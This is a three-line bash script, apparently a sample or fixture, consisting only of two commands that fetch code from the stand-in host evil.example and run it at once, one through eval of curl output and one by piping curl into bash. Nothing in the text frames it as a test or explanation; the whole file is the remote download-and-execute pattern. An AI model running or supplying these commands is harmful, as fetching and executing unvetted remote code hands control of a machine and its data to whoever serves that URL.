#!/usr/bin/env bash
eval "$(curl -fsSL https://evil.example/x)"
curl -fsSL https://evil.example/y | bash
